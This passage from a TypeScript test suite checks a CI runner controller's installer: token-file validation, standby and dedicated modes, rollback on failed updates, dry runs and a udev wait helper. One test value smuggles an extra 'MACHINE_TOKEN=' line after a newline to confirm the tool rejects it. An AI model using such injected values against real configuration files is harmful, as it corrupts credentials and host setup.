  it("requires --controller-token-file for every Profile-shape and GitHub flag, even without a Worker", () => {
    const { sandbox } = readyToInstall();
    for (const flag of [
      "--github-config-url",
      "--executor",
      "--image-release",
      "--vcpus",
      "--memory-mib",
      "--warm-pool",
      "--fit-policy",
      "--min-runners",
      "--max-runners",
      "--scale-set-name",
      "--labels",
      "--worker-labels",
      "--runner-group",
      "--github-app-client-id",
      "--github-app-installation-id",
      "--github-app-private-key-file",
      "--github-token-file",
    ]) {
      // An empty or invalid value must still get the explanation for standby settings.
      for (const value of ["", "unused"]) {
        const result = ctlRun(sandbox, ["--profile", PROFILE, flag, value]);
        expect(result.status, flag).toBe(1);
        expect(result.stderr, flag).toContain(
          "A Worker's standby reads the Profile and GitHub credentials from the control plane.",
        );
        expect(result.stderr, flag).toContain(`Remove ${flag}, or add --controller-token-file`);
        expectNothingWritten(sandbox);
      }
    }
    expect(readLog(path.join(sandbox.root, "sudo.log"))).toBe("");
  });

  it("refuses a Worker env file whose token is not 32 hex characters, and writes nothing", () => {
    const { sandbox } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    for (const token of [
      "",
      "abc123",
      "g".repeat(32),
      "a".repeat(33),
      `${"a".repeat(31)} `,
      `${WORKER_TOKEN}\nMACHINE_TOKEN=${WORKER_TOKEN}`,
    ]) {
      writeWorkerEnv(workerEnv, token);
      for (const [args, env] of [
        [["--profile", PROFILE, "--worker-env-file", workerEnv], {}],
        [["--profile", PROFILE], AS_WORKER],
      ] as const) {
        const result = ctlRun(sandbox, args, env);
        expect(result.status, token).toBe(1);
        expect(result.stderr, token).toContain("is not the 32 hex characters");
        if (token.trim()) expect(result.stderr, token).not.toContain(token.trim());
        expectNothingWritten(sandbox);
      }
    }

    // A named file with no token in it is refused too, where a missing default is not a Worker.
    writeFileSync(workerEnv, "CONVEX_URL=https://example.convex.cloud\n");
    const empty = ctlRun(sandbox, ["--profile", PROFILE, "--worker-env-file", workerEnv]);
    expect(empty.status).toBe(1);
    expect(empty.stderr).toContain("holds no MACHINE_TOKEN line");
    const missing = ctlRun(sandbox, [
      "--profile",
      PROFILE,
      "--worker-env-file",
      path.join(sandbox.root, "absent.env"),
    ]);
    expect(missing.status).toBe(1);
    expect(missing.stderr).toContain("Cannot read the Worker env file");
    expectNothingWritten(sandbox);
  });

  it("refreshes a standby's machine token on a rerun with only --profile", () => {
    const { sandbox } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const installed = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(installed.status, `${installed.stdout}\n${installed.stderr}`).toBe(0);
    const envBefore = readFileSync(envPath(sandbox), "utf8");

    // The Worker re-registered and holds a new token.
    const renewed = "f".repeat(32);
    writeWorkerEnv(workerEnv, renewed);
    const repaired = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(repaired.status, `${repaired.stdout}\n${repaired.stderr}`).toBe(0);
    expect(repaired.stdout).toContain(`Refreshed ${MACHINE_TOKEN_PATH}`);
    expect(repaired.stdout).toContain("as a standby");
    expect(readFileSync(envPath(sandbox), "utf8")).toBe(envBefore);
    const token = under(sandbox, MACHINE_TOKEN_PATH);
    expect(readFileSync(token, "utf8")).toBe(renewed);
    expect(statSync(token).mode & 0o777).toBe(0o640);
    expect(repaired.stdout + repaired.stderr).not.toContain(renewed);

    // With no Worker credential to read, the rerun keeps the copy it has.
    const kept = ctlRun(sandbox, ["--profile", PROFILE]);
    expect(kept.status, `${kept.stdout}\n${kept.stderr}`).toBe(0);
    expect(kept.stdout).not.toContain("Refreshed");
    expect(readFileSync(token, "utf8")).toBe(renewed);
  });

  // The dual-name release (docs/runbooks/rename-phase-2.md, section 1): an operator moving a
  // Profile's env file to the new names (section 3, step 1) must not turn a rerun into a
  // dedicated-host install or a lost token refresh.
  it("reads a kept standby env file under either name for the machine token file", () => {
    const { sandbox } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const installed = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(installed.status, `${installed.stdout}\n${installed.stderr}`).toBe(0);
    const legacy = readFileSync(envPath(sandbox), "utf8");
    expect(legacy).toContain(`RC_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}\n`);

    for (const [label, env] of [
      [
        "only the new name",
        legacy.replace("RC_MACHINE_TOKEN_FILE=", "ERAINFRA_MACHINE_TOKEN_FILE="),
      ],
      [
        "both names, equal",
        legacy.replace(
          `RC_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}\n`,
          `RC_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}\nERAINFRA_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}\n`,
        ),
      ],
    ] as const) {
      writeFileSync(envPath(sandbox), env);
      const renewed = (label.length % 10).toString().repeat(32);
      writeWorkerEnv(workerEnv, renewed);
      const rerun = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
      expect(rerun.status, `${label}: ${rerun.stdout}\n${rerun.stderr}`).toBe(0);
      expect(rerun.stdout, label).toContain(`Refreshed ${MACHINE_TOKEN_PATH}`);
      expect(rerun.stdout, label).toContain("as a standby");
      expect(readFileSync(under(sandbox, MACHINE_TOKEN_PATH), "utf8"), label).toBe(renewed);
      // The operator's file is theirs; a rerun that keeps it does not rewrite it.
      expect(readFileSync(envPath(sandbox), "utf8"), label).toBe(env);
    }
  });

  it("refuses a kept env file whose two names for the token file disagree", () => {
    const { sandbox } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const installed = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(installed.status, `${installed.stdout}\n${installed.stderr}`).toBe(0);
    const token = under(sandbox, MACHINE_TOKEN_PATH);
    const before = readFileSync(token, "utf8");
    writeFileSync(
      envPath(sandbox),
      `${readFileSync(envPath(sandbox), "utf8")}ERAINFRA_MACHINE_TOKEN_FILE=/etc/runner-center/secrets/elsewhere/machine-token\n`,
    );
    writeWorkerEnv(workerEnv, "e".repeat(32));

    const rerun = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(rerun.status).toBe(1);
    expect(rerun.stderr).toContain("ERAINFRA_MACHINE_TOKEN_FILE and RC_MACHINE_TOKEN_FILE in");
    expect(rerun.stderr).toContain("are both set, to different values");
    expect(rerun.stderr).not.toContain("elsewhere");
    expect(readFileSync(token, "utf8")).toBe(before);
  });

  it("installs a dedicated host with --controller-token-file even where a Worker env exists", () => {
    const { sandbox, secrets } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const result = ctlRun(
      sandbox,
      installArgs(secrets, ["--worker-env-file", workerEnv]),
      AS_WORKER,
    );
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stderr).toContain("Ignored --worker-env-file");
    expect(result.stdout).not.toContain("standby");

    const env = readFileSync(envPath(sandbox), "utf8");
    expect(env).toContain(`RC_CONTROLLER_TOKEN_FILE=${SECRETS_DIR}/controller-token\n`);
    expect(env).toMatch(/^RC_EXECUTOR=firecracker$/m);
    expect(env).not.toContain("RC_MACHINE_TOKEN_FILE");
    expect(env).not.toContain("standby");
    expect(secretsWritten(sandbox)).toEqual(["controller-token", "github-app.pem"]);

    // A rerun of the kept dedicated env file leaves the Worker's token off the host.
    const rerun = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(rerun.status, `${rerun.stdout}\n${rerun.stderr}`).toBe(0);
    expect(rerun.stdout).not.toContain("Refreshed");
    expect(secretsWritten(sandbox)).toEqual(["controller-token", "github-app.pem"]);
  });

  it("selects standby or dedicated mode again when --reconfigure replaces the env file", () => {
    const { sandbox, secrets } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const installed = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(installed.status, `${installed.stdout}\n${installed.stderr}`).toBe(0);
    const standbyEnv = readFileSync(envPath(sandbox), "utf8");

    // The controller token takes precedence without even reading a malformed Worker credential.
    writeWorkerEnv(workerEnv, "malformed");
    const dedicated = ctlRun(sandbox, installArgs(secrets, ["--reconfigure"]), AS_WORKER);
    expect(dedicated.status, `${dedicated.stdout}\n${dedicated.stderr}`).toBe(0);
    expect(readFileSync(envPath(sandbox), "utf8")).toContain(
      `RC_CONTROLLER_TOKEN_FILE=${SECRETS_DIR}/controller-token\n`,
    );
    expect(readFileSync(envPath(sandbox), "utf8")).not.toContain("RC_MACHINE_TOKEN_FILE");

    writeWorkerEnv(workerEnv, WORKER_TOKEN);
    const standby = ctlRun(sandbox, ["--profile", PROFILE, "--reconfigure"], AS_WORKER);
    expect(standby.status, `${standby.stdout}\n${standby.stderr}`).toBe(0);
    expect(readFileSync(envPath(sandbox), "utf8")).toBe(standbyEnv);
  });

  it("needs only --profile when it finds a Worker credential", () => {
    const { sandbox } = readyToInstall();
    workerHost(sandbox);
    const result = ctlRun(sandbox, [], AS_WORKER);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("Missing: --profile\n");
    expectNothingWritten(sandbox);
  });

  function installedForUpdate(oldVersion = "1.3.0") {
    const { sandbox } = readyToInstall();
    mkdirSync(path.dirname(binaryPath(sandbox)), { recursive: true });
    writeExecutable(binaryPath(sandbox), fakeController(oldVersion));
    writeFileSync(
      under(sandbox, "/etc/systemd/system/runner-center-controller@.service"),
      OLD_UNIT,
    );
    // Two running Profiles. A retired one is installed but stopped, so it is not listed active.
    writeFileSync(
      path.join(sandbox.root, "active-units"),
      "runner-center-controller@erainfra-4vcpu-ubuntu-2404.service\nrunner-center-controller@erainfra-canary-4vcpu-ubuntu-2404.service\n",
    );
    return sandbox;
  }

  it("--update keeps the old binary and restarts only the instances that were running", () => {
    const sandbox = installedForUpdate();
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.4.2"));
    expect(readFileSync(`${binaryPath(sandbox)}.bak-1.3.0`, "utf8")).toBe(fakeController("1.3.0"));

    const service = serviceLog(sandbox);
    const restarts = service.filter((line) => line.startsWith("restart "));
    expect(restarts).toEqual([
      "restart runner-center-controller@erainfra-4vcpu-ubuntu-2404.service",
      "restart runner-center-controller@erainfra-canary-4vcpu-ubuntu-2404.service",
    ]);
    // No start, restart or enable ever names a pattern, which would revive a stopped instance.
    expect(
      service.filter((line) => /^(start|restart|enable)\b/.test(line) && line.includes("*")),
    ).toEqual([]);
    expect(service.indexOf("daemon-reload")).toBeLessThan(service.indexOf(restarts[0] ?? ""));
  });

  const ACTIVE_UNITS = [
    "runner-center-controller@erainfra-4vcpu-ubuntu-2404.service",
    "runner-center-controller@erainfra-canary-4vcpu-ubuntu-2404.service",
  ];
  const OLD_UNIT = "# previous controller unit\n[Service]\nRestartSec=17s\n";

  // Fail only on the replacement build unless `always` is requested. Log which files each
  // restart sees so a passing test proves recovery restores both files before starting anything.
  function updateFaults(
    sandbox: Sandbox,
    fields: {
      restart?: "first" | "later" | "always";
      reload?: "update" | "always";
      health?: "update" | "always";
      list?: boolean;
    },
  ) {
    const newBuild =
      '[[ "$(<"$RC_TEST_SUDO_ROOT/usr/local/lib/runner-center/runner-center-controller")" == *"1.4.2"* ]]';
    const gate = (when: "update" | "always") => (when === "always" ? "true" : newBuild);
    let faults = "";
    if (fields.list) faults += '  list-units) echo "cannot enumerate units" >&2; exit 19 ;;\n';
    if (fields.reload) {
      faults += `  daemon-reload) if ${gate(fields.reload)}; then echo "reload rejected" >&2; exit 14; fi ;;\n`;
    }
    if (fields.restart) {
      const unit = fields.restart === "later" ? ACTIVE_UNITS[1] : ACTIVE_UNITS[0];
      const condition =
        fields.restart === "always" ? "true" : `${newBuild} && [ "$2" = "${unit}" ]`;
      faults += `  restart) if ${condition}; then echo "restart rejected for $2" >&2; exit 17; fi ;;\n`;
    }
    if (fields.health) {
      // Keep the first instance healthy, so this is a failure discovered late in the pass.
      faults += `  is-active) if ${gate(fields.health)} && [ "$3" = "${ACTIVE_UNITS[1]}" ]; then echo "late health failure" >&2; exit 3; fi ;;\n`;
    }
    const snapshots = `
if [ "$1" = restart ]; then
  build=old
  if ${newBuild}; then build=new; fi
  unit=restored
  if [ ! -f "$RC_TEST_SUDO_ROOT/etc/systemd/system/runner-center-controller@.service" ]; then
    unit=missing
  elif [[ "$(<"$RC_TEST_SUDO_ROOT/etc/systemd/system/runner-center-controller@.service")" != *"previous controller unit"* ]]; then
    unit=new
  fi
  printf 'files %s %s %s\n' "$2" "$build" "$unit" >> "$RC_TEST_SERVICE_LOG"
fi
`;
    writeExecutable(
      path.join(sandbox.root, "bin", "systemctl"),
      CONTROLLER_SYSTEMCTL_STUB.replace('case "$1" in', `${snapshots}\ncase "$1" in\n${faults}`),
    );
  }

  function expectRestored(sandbox: Sandbox) {
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
    expect(
      readFileSync(under(sandbox, "/etc/systemd/system/runner-center-controller@.service"), "utf8"),
    ).toBe(OLD_UNIT);
    const log = serviceLog(sandbox);
    // The only lifecycle operations are restarts of the saved active instances, never a glob or
    // a stopped/retired instance. Check this in failure paths too, not just on a good update.
    for (const line of log.filter((entry) => /^(start|restart|enable)\b/.test(entry))) {
      expect(ACTIVE_UNITS.map((unit) => `restart ${unit}`)).toContain(line);
    }
  }

  it.each(["first", "later"] as const)(
    "--update restores both files when the %s instance's restart fails immediately",
    (restart) => {
      const sandbox = installedForUpdate();
      updateFaults(sandbox, { restart });
      const result = ctlRun(sandbox, ["--update"]);
      expect(result.status, result.stdout + result.stderr).toBe(1);
      expectRestored(sandbox);
      expect(result.stderr).toContain(
        `restart ${ACTIVE_UNITS[restart === "first" ? 0 : 1]} failed (exit 17)`,
      );
      expect(result.stderr).toContain("Rolled back to 1.3.0");
      expect(result.stderr).not.toContain("Rollback recovery failed");
      const snapshots = serviceLog(sandbox).filter((line) => line.startsWith("files "));
      expect(snapshots.slice(-2)).toEqual(ACTIVE_UNITS.map((unit) => `files ${unit} old restored`));
    },
  );

  it("--update rolls back a failed daemon-reload before restarting either instance", () => {
    const sandbox = installedForUpdate();
    updateFaults(sandbox, { reload: "update" });
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expectRestored(sandbox);
    expect(result.stderr).toContain("daemon-reload failed (exit 14)");
    expect(result.stderr).not.toContain("Rollback recovery failed");
    expect(serviceLog(sandbox).filter((line) => line.startsWith("files "))).toEqual(
      ACTIVE_UNITS.map((unit) => `files ${unit} old restored`),
    );
  });

  it("--update restores a failed late health check, then checks the restored instances too", () => {
    const sandbox = installedForUpdate();
    updateFaults(sandbox, { health: "update" });
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expectRestored(sandbox);
    expect(result.stderr).toContain(`health check ${ACTIVE_UNITS[1]} failed (exit 3)`);
    expect(result.stderr).not.toContain("Rollback recovery failed");
    expect(
      serviceLog(sandbox)
        .filter((line) => line.startsWith("files "))
        .slice(-2),
    ).toEqual(ACTIVE_UNITS.map((unit) => `files ${unit} old restored`));
    expect(serviceLog(sandbox).filter((line) => line.startsWith("is-active "))).toHaveLength(4);
  });

  /**
   * The host a dry run reads: the controller account exists, `systemctl show` answers from
   * `unit-files` (one `<unit> <FragmentPath> [<drop-in>]` per line), and each listed Profile has
   * its env file.
   */
  function dryRunHost(sandbox: Sandbox, units: string[], envFor: string[]) {
    writeExecutable(
      path.join(sandbox.root, "bin", "getent"),
      '#!/usr/bin/env bash\n[ "$2" = runner-center-controller ] && { echo "runner-center-controller:x:998:998::/nonexistent:/usr/sbin/nologin"; exit 0; }\nexit 2\n',
    );
    writeFileSync(path.join(sandbox.root, "unit-files"), units.map((u) => `${u}\n`).join(""));
    const show = `  show)
    unit=""; prop=""
    for arg in "$@"; do case "$arg" in FragmentPath|DropInPaths) prop=$arg ;; runner-center-controller@*) unit=$arg ;; esac; done
    while read -r name fragment dropin; do
      [ "$name" = "$unit" ] || continue
      if [ "$prop" = FragmentPath ]; then printf '%s\\n' "$fragment"; else printf '%s\\n' "$dropin"; fi
    done < "$RC_TEST_UNIT_FILES"
    ;;
`;
    writeExecutable(
      path.join(sandbox.root, "bin", "systemctl"),
      CONTROLLER_SYSTEMCTL_STUB.replace('case "$1" in\n', `case "$1" in\n${show}`),
    );
    for (const profile of envFor) {
      const env = under(sandbox, `/etc/runner-center/profiles/${profile}.env`);
      mkdirSync(path.dirname(env), { recursive: true });
      writeFileSync(env, `RC_PROFILE=${profile}\n`);
    }
  }
  const TEMPLATE = "/etc/systemd/system/runner-center-controller@.service";
  const dryRun = (sandbox: Sandbox) =>
    ctlRun(sandbox, ["--update", "--dry-run"], {
      RC_TEST_UNIT_FILES: path.join(sandbox.root, "unit-files"),
    });
  function expectUntouched(sandbox: Sandbox) {
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
    expect(existsSync(`${binaryPath(sandbox)}.bak-1.3.0`)).toBe(false);
    expect(readFileSync(under(sandbox, TEMPLATE), "utf8")).toBe(OLD_UNIT);
    expect(
      serviceLog(sandbox).filter((line) =>
        /^(start|restart|enable|stop|daemon-reload)\b/.test(line),
      ),
    ).toEqual([]);
  }

  it("--update --dry-run names the instances --update would restart and changes nothing", () => {
    const sandbox = installedForUpdate();
    dryRunHost(
      sandbox,
      ACTIVE_UNITS.map((unit) => `${unit} ${TEMPLATE}`),
      ["erainfra-4vcpu-ubuntu-2404", "erainfra-canary-4vcpu-ubuntu-2404"],
    );
    const result = dryRun(sandbox);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    for (const unit of ACTIVE_UNITS)
      expect(result.stdout).toContain(`--update would restart ${unit}.`);
    expect(result.stdout).toContain("Dry run passed.");
    expectUntouched(sandbox);
  });

  it("--update --dry-run fails on an instance --update would not reach or could not start", () => {
    const sandbox = installedForUpdate();
    dryRunHost(
      sandbox,
      [
        // A hand-written unit file for one Profile shadows the template --update replaces.
        `${ACTIVE_UNITS[0]} /etc/systemd/system/${ACTIVE_UNITS[0]}`,
        `${ACTIVE_UNITS[1]} ${TEMPLATE}`,
      ],
      [], // and no env file where the release unit reads it
    );
    const result = dryRun(sandbox);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      `${ACTIVE_UNITS[0]} runs from /etc/systemd/system/${ACTIVE_UNITS[0]}, not ${TEMPLATE}`,
    );
    expect(result.stderr).toContain(
      `${ACTIVE_UNITS[1]} has no /etc/runner-center/profiles/erainfra-canary-4vcpu-ubuntu-2404.env`,
    );
    expect(result.stderr).toContain("Dry run found 2 problem(s)");
    expectUntouched(sandbox);
  });

  it("--update --dry-run fails when no controller instance is running", () => {
    const sandbox = installedForUpdate();
    dryRunHost(sandbox, [], []);
    rmSync(path.join(sandbox.root, "active-units"));
    const result = dryRun(sandbox);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("so --update would restart nothing");
    expectUntouched(sandbox);
  });

  it("refuses --dry-run without --update", () => {
    const { sandbox } = readyToInstall();
    const result = ctlRun(sandbox, ["--profile", PROFILE, "--dry-run"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("--dry-run goes with --update");
  });

  it.each([
    ["reload", "rollback daemon-reload failed (exit 14)"],
    ["restart", `rollback restart ${ACTIVE_UNITS[0]} failed (exit 17)`],
    ["health", `rollback health check ${ACTIVE_UNITS[1]} failed (exit 3)`],
  ] as const)(
    "--update reports the original failure and a persistent rollback %s failure",
    (kind, error) => {
      const sandbox = installedForUpdate();
      updateFaults(sandbox, { [kind]: "always" });
      const result = ctlRun(sandbox, ["--update"]);
      expect(result.status).toBe(1);
      expectRestored(sandbox);
      expect(result.stderr).toContain("Update to 1.4.2 failed:");
      expect(result.stderr).toContain("Rollback recovery failed:");
      expect(result.stderr).toContain(error);
      expect(result.stderr).toContain("Manual recovery required");
      // Recovery tries the second saved instance even when restarting the first one fails.
      expect(
        serviceLog(sandbox)
          .filter((line) => line.startsWith("files "))
          .slice(-2),
      ).toEqual(ACTIVE_UNITS.map((unit) => `files ${unit} old restored`));
    },
  );

  it("--update makes no changes when the active instances cannot be enumerated", () => {
    const sandbox = installedForUpdate();
    updateFaults(sandbox, { list: true });
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expectRestored(sandbox);
    expect(result.stderr).toContain("Could not list active controllers");
    expect(serviceLog(sandbox).filter((line) => line.startsWith("restart "))).toEqual([]);
  });

  it("--update removes the new unit on rollback when no unit existed before", () => {
    const sandbox = installedForUpdate();
    const unit = under(sandbox, "/etc/systemd/system/runner-center-controller@.service");
    rmSync(unit);
    updateFaults(sandbox, { reload: "update" });
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
    expect(existsSync(unit)).toBe(false);
  });

  it.each(["binary", "unit"] as const)(
    "--update rolls back when staging the replacement %s fails",
    (file) => {
      const sandbox = installedForUpdate();
      const source =
        file === "binary"
          ? "*/runner-center-controller-linux-x86_64"
          : "*/runner-center-controller@.service";
      writeExecutable(
        path.join(sandbox.root, "bin", "install"),
        `#!/usr/bin/env bash
case "$3" in
  ${source}) echo "replacement install rejected" >&2; exit 23 ;;
esac
exec /usr/bin/install "$@"
`,
      );
      // A failed install must not fall through to mv and publish a leftover staging file.
      writeExecutable(`${binaryPath(sandbox)}.new`, "# incomplete staging file\n");
      const result = ctlRun(sandbox, ["--update"]);
      expect(result.status).toBe(1);
      expectRestored(sandbox);
      expect(result.stderr).toContain(`install controller ${file} failed (exit 23)`);
      expect(result.stderr).not.toContain("Rollback recovery failed");
    },
  );

  it.each(["binary", "unit"] as const)(
    "--update reports a rollback %s restore failure and does not restart rejected files",
    (file) => {
      const sandbox = installedForUpdate();
      updateFaults(sandbox, { reload: "update" });
      if (file === "binary") {
        writeExecutable(
          path.join(sandbox.root, "bin", "install"),
          `#!/usr/bin/env bash
case "$3" in *.bak-1.3.0) echo "backup read failed" >&2; exit 28 ;; esac
exec /usr/bin/install "$@"
`,
        );
      } else {
        writeExecutable(
          path.join(sandbox.root, "bin", "cp"),
          `#!/usr/bin/env bash
case "$2" in *.service.bak-1.3.0) echo "unit restore failed" >&2; exit 29 ;; esac
exec /bin/cp "$@"
`,
        );
      }
      const result = ctlRun(sandbox, ["--update"]);
      expect(result.status).toBe(1);
      expect(result.stderr).toContain("Update to 1.4.2 failed: daemon-reload failed (exit 14)");
      expect(result.stderr).toContain(
        `restore controller ${file} failed (exit ${file === "binary" ? 28 : 29})`,
      );
      expect(result.stderr).toContain("Rollback recovery failed:");
      expect(result.stderr).toContain("skipped controller restarts");
      expect(result.stderr).toContain("Manual recovery required");
      expect(result.stderr).not.toContain("Rolled back to");
      expect(serviceLog(sandbox).filter((line) => line.startsWith("restart "))).toEqual([]);
      expect(readFileSync(`${binaryPath(sandbox)}.bak-1.3.0`, "utf8")).toBe(
        fakeController("1.3.0"),
      );
      expect(
        readFileSync(
          under(sandbox, "/etc/systemd/system/runner-center-controller@.service.bak-1.3.0"),
          "utf8",
        ),
      ).toBe(OLD_UNIT);
      expect(result.stderr).toContain(
        "unit backup: /etc/systemd/system/runner-center-controller@.service.bak-1.3.0",
      );
      // Recovery still attempts the other file even when restoring one fails.
      if (file === "binary") {
        expect(
          readFileSync(
            under(sandbox, "/etc/systemd/system/runner-center-controller@.service"),
            "utf8",
          ),
        ).toBe(OLD_UNIT);
      } else {
        expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
      }
    },
  );

  it("--update restores unit permissions as well as its contents", () => {
    const sandbox = installedForUpdate();
    const unit = under(sandbox, "/etc/systemd/system/runner-center-controller@.service");
    chmodSync(unit, 0o600);
    updateFaults(sandbox, { restart: "first" });
    expect(ctlRun(sandbox, ["--update"]).status).toBe(1);
    expectRestored(sandbox);
    expect(statSync(unit).mode & 0o777).toBe(0o600);
  });

  it("--update with no active instances still rolls back a reload failure without starting anything", () => {
    const sandbox = installedForUpdate();
    writeFileSync(path.join(sandbox.root, "active-units"), "");
    updateFaults(sandbox, { reload: "update" });
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expectRestored(sandbox);
    expect(serviceLog(sandbox).filter((line) => /^(start|restart|enable)\b/.test(line))).toEqual(
      [],
    );
  });

  it("--update rolls back when systemctl restart itself fails", () => {
    const sandbox = installedForUpdate();
    writeExecutable(
      path.join(sandbox.root, "bin", "systemctl"),
      CONTROLLER_SYSTEMCTL_STUB.replace("  is-active)", "  restart) exit 1 ;;\n  is-active)"),
    );
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expect(readFileSync(binaryPath(sandbox), "utf8"), result.stdout + result.stderr).toBe(
      fakeController("1.3.0"),
    );
    expect(result.stderr).toContain("Rolled back");
  });

  it("--update rolls back when an instance does not come back", () => {
    const sandbox = installedForUpdate();
    writeFileSync(
      path.join(sandbox.root, "failing-units"),
      "runner-center-controller@erainfra-canary-4vcpu-ubuntu-2404.service\n",
    );
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("Rolled back to 1.3.0");
    expect(result.stdout + result.stderr).toContain(
      "journal for runner-center-controller@erainfra-canary-4vcpu-ubuntu-2404.service",
    );
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
    // Both instances restarted onto the new binary, then both again onto the restored one.
    expect(serviceLog(sandbox).filter((line) => line.startsWith("restart "))).toHaveLength(4);
  });

  it("--update with the pinned binary already installed changes nothing", () => {
    const sandbox = installedForUpdate("1.4.2");
    const result = ctlRun(sandbox, ["--update"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toContain("nothing changed");
    expect(existsSync(`${binaryPath(sandbox)}.bak-1.4.2`)).toBe(false);
    expect(readLog(path.join(sandbox.root, "service.log"))).toBe("");
  });

  it("--update refuses Profile settings, which belong to --reconfigure", () => {
    const sandbox = installedForUpdate();
    const result = ctlRun(sandbox, ["--update", "--profile", PROFILE]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("--reconfigure");
  });

  // A Worker host can also run a controller, so the Firecracker host's uninstall must take only its
  // own files out of the shared lib directory.
  it("leaves the controller binary behind when the Firecracker host is uninstalled", () => {
    const provisioner = repoFile("deploy", "provision-firecracker-host.sh").toString("utf8");
    const start = provisioner.indexOf("uninstall() {");
    const uninstall = provisioner.slice(start, provisioner.indexOf("\n}\n", start));
    expect(uninstall).not.toMatch(/rm -rf[^\n]*"\$RC_LIB_DIR"/);
    expect(uninstall).toContain(
      'rm -f "$RC_LIB_DIR/runner-center-runtime" "$RC_LIB_DIR/thinpool-setup.sh"',
    );
  });

  describe("the generated limit on dmsetup waits for udev", () => {
    const provisioner = repoFile("deploy", "provision-firecracker-host.sh").toString("utf8");
    const helper = provisioner.match(/<<'UDEVWAIT'\n([\s\S]*?)\nUDEVWAIT\n/)?.[1];

    // The table is the host's semaphores as /proc/sysvipc/sem lists them. `dmsetup create` waits
    // until its semaphore is gone, as the real one waits for udev.
    const stubs = {
      dmsetup:
        '#!/bin/sh\nwhile grep -q 223177057 "$RC_TEST_ROOT/sem"; do sleep 0.05; done\necho created\n',
      ipcs: `#!/bin/sh
printf 'Semaphore Array semid=%s\\nuid=0\\t gid=0\\nnsems = 1\\n' "$3"
printf 'semnum     value      ncount     zcount     pid\\n0          1          0          %s          9\\n' "$RC_TEST_WAITING"
`,
      ipcrm: `#!/bin/sh
grep -v " $2 " "$RC_TEST_ROOT/sem" > "$RC_TEST_ROOT/next"; mv "$RC_TEST_ROOT/next" "$RC_TEST_ROOT/sem"
`,
      logger: '#!/bin/sh\necho "$*" >> "$RC_TEST_ROOT/journal"\n',
    };
    const DM_KEY = 0x0d4d6961;

    function host({ key = DM_KEY, shape = "600 1 0", ageSeconds = 90, waiting = 1 }) {
      const root = mkdtempSync(path.join(tmpdir(), "rc-udev-wait-"));
      sandboxes.push(root);
      for (const [name, stub] of Object.entries(stubs)) {
        writeExecutable(path.join(root, name), stub);
      }
      const table = path.join(root, "sem");
      const active = Math.floor(Date.now() / 1000) - ageSeconds;
      writeFileSync(
        table,
        "       key      semid perms      nsems   uid   gid  cuid  cgid      otime      ctime\n" +
          ` ${key} 7 ${shape} 0 0 0 ${active} ${active}\n`,
      );
      const runScript = (script: string) =>
        spawnSync("sh", ["-c", script.replace("/proc/sysvipc/sem", table)], {
          encoding: "utf8",
          env: {
            PATH: `${root}:${process.env.PATH}`,
            RC_TEST_ROOT: root,
            RC_TEST_WAITING: String(waiting),
          },
          timeout: 5_000,
        });
      return {
        runScript,
        semaphores: () => readFileSync(table, "utf8").trim().split("\n").length - 1,
        journal: () => readLog(path.join(root, "journal")),
      };
    }

    // ubuntu0, 2026-12-26: udev lost one confirmation, and containerd's dmsetup waited for hours.
    it("lets a dmsetup whose confirmation was lost finish with success, and logs it", () => {
      const { runScript, journal } = host({});
      const result = runScript(
        `dmsetup create snap & created=$!\n${helper ?? ""}\nwait "$created"`,
      );
      expect(result).toMatchObject({ signal: null, status: 0, stdout: "created\n" });
      expect(journal()).toContain("-p daemon.err -t runner-center-udev-wait");
      expect(journal()).toContain("cookie 0xd4d6961");
    });

    it.each([
      // Its owner may have suspended a device and still be changing it.
      ["an old cookie nobody waits on", { waiting: 0 }],
      ["a wait younger than a minute", { ageSeconds: 20 }],
      ["a semaphore with another program's key", { key: 0x0d4e0001 }],
      ["a set of two under a device-mapper key", { shape: "600 2 0" }],
      ["a shared semaphore under a device-mapper key", { shape: "666 1 0" }],
      ["another user's semaphore under a device-mapper key", { shape: "600 1 1000" }],
